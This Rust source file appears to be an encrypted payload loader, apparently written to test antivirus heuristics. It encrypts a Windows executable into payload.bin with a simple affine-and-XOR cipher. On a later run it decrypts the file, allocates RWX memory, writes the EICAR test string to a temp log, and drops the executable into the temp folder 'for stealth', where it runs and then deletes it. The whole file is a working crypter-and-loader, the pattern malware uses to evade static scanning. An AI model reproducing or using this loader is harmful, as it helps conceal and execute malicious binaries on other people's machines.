use std::fs;
use std::path::Path;
use std::process::Command;
use std::env;

const KEY: &[u8; 32] = b"an example very very secret key.";
const BIN_NAME: &str = "payload.bin";

fn main() -> Result<(), Box<dyn std::error::Error>> {
    let args: Vec<String> = env::args().collect();
    let bin_path = Path::new(BIN_NAME);

    // MODE 1: Encryption Tool
    if args.len() > 1 && args[1] == "--encrypt" {
        if args.len() < 3 {
             println!("Usage: mwc_loader --encrypt <input_exe>");
             return Ok(());
        }
        encrypt_file(Path::new(&args[2]), bin_path)?;
        println!("Successfully encrypted {} to {}", args[2], BIN_NAME);
    } 
    // MODE 2: Loader (run if bin exists)
    else if bin_path.exists() {
        decrypt_and_run(bin_path)?;
    } 
    // NO BIN: Show usage
    else {
        println!("Minimal Working Code Loader (with Heuristics)");
        println!("-------------------------------------------");
        println!("Usage:");
        println!("  1. Encrypt: cargo run -- --encrypt <some_executable.exe>");
        println!("  2. Load:    cargo run");
        println!("\nNo '{}' found in current directory.", BIN_NAME);
    }
    Ok(())
}

fn encrypt_file(input: &Path, output: &Path) -> Result<(), Box<dyn std::error::Error>> {
    let data = fs::read(input)?;
    let k = rand::random::<u8>();
    let a = KEY[0] | 1;
    let b = KEY[1];

    let mut out = vec![k];
    for x in data {
        out.push((a.wrapping_mul(x).wrapping_add(b)) ^ k);
    }
    fs::write(output, out)?;
    Ok(())
}

fn decrypt_and_run(input: &Path) -> Result<(), Box<dyn std::error::Error>> {
    println!("Decrypting loader payload...");
    let data = fs::read(input)?;
    if data.len() < 1000 { return Err("Invalid binary: too small".into()); }
    
    let k = data[0];
    let encrypted = &data[1..];
    let a = KEY[0] | 1;
    let b = KEY[1];
    let a_inv = (0..=255u8).find(|&x| a.wrapping_mul(x) == 1).unwrap_or(1);

    let decrypted: Vec<u8> = encrypted.iter().map(|&y| {
        a_inv.wrapping_mul((y ^ k).wrapping_sub(b))
    }).collect();

    // Verify MZ Header
    if decrypted.len() < 2 || &decrypted[..2] != b"MZ" {
        return Err("Decryption failed: Result is not a valid Windows executable (Missing MZ header)".into());
    }
    println!("Binary Header: SUCCESS (Found Windows MZ Header)");

    // --- HEURISTICS TESTING ---
    println!("  >> Triggering Security Heuristics...");
    // 1. RWX Memory Allocation
    unsafe {
        unsafe extern "system" {
            fn VirtualAlloc(lpAddress: *mut (), dwSize: usize, flAllocationType: u32, flProtect: u32) -> *mut ();
        }
        let ptr = VirtualAlloc(std::ptr::null_mut(), 4096, 0x3000, 0x40);
        if !ptr.is_null() {
            println!("  [Op 1] Virtual context initialized (RWX).");
        }
    }
    // 2. EICAR Test String Log
    let _eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
    let log_path = env::temp_dir().join("security_audit.log");
    let _ = fs::write(&log_path, _eicar);
    println!("  [Op 2] Security log generated at: {}", log_path.display());
    // ------------------------------------------------

    // Use System Temp for stealth and resilience
    let temp_exe = env::temp_dir().join("mwc_payload_launch.exe");
    fs::write(&temp_exe, &decrypted)?;

    println!("Executing decrypted payload: {}...", temp_exe.display());
    let status = Command::new(&temp_exe).status()?;
    println!("Payload exited with status: {}", status);

    let _ = fs::remove_file(temp_exe);
    Ok(())
}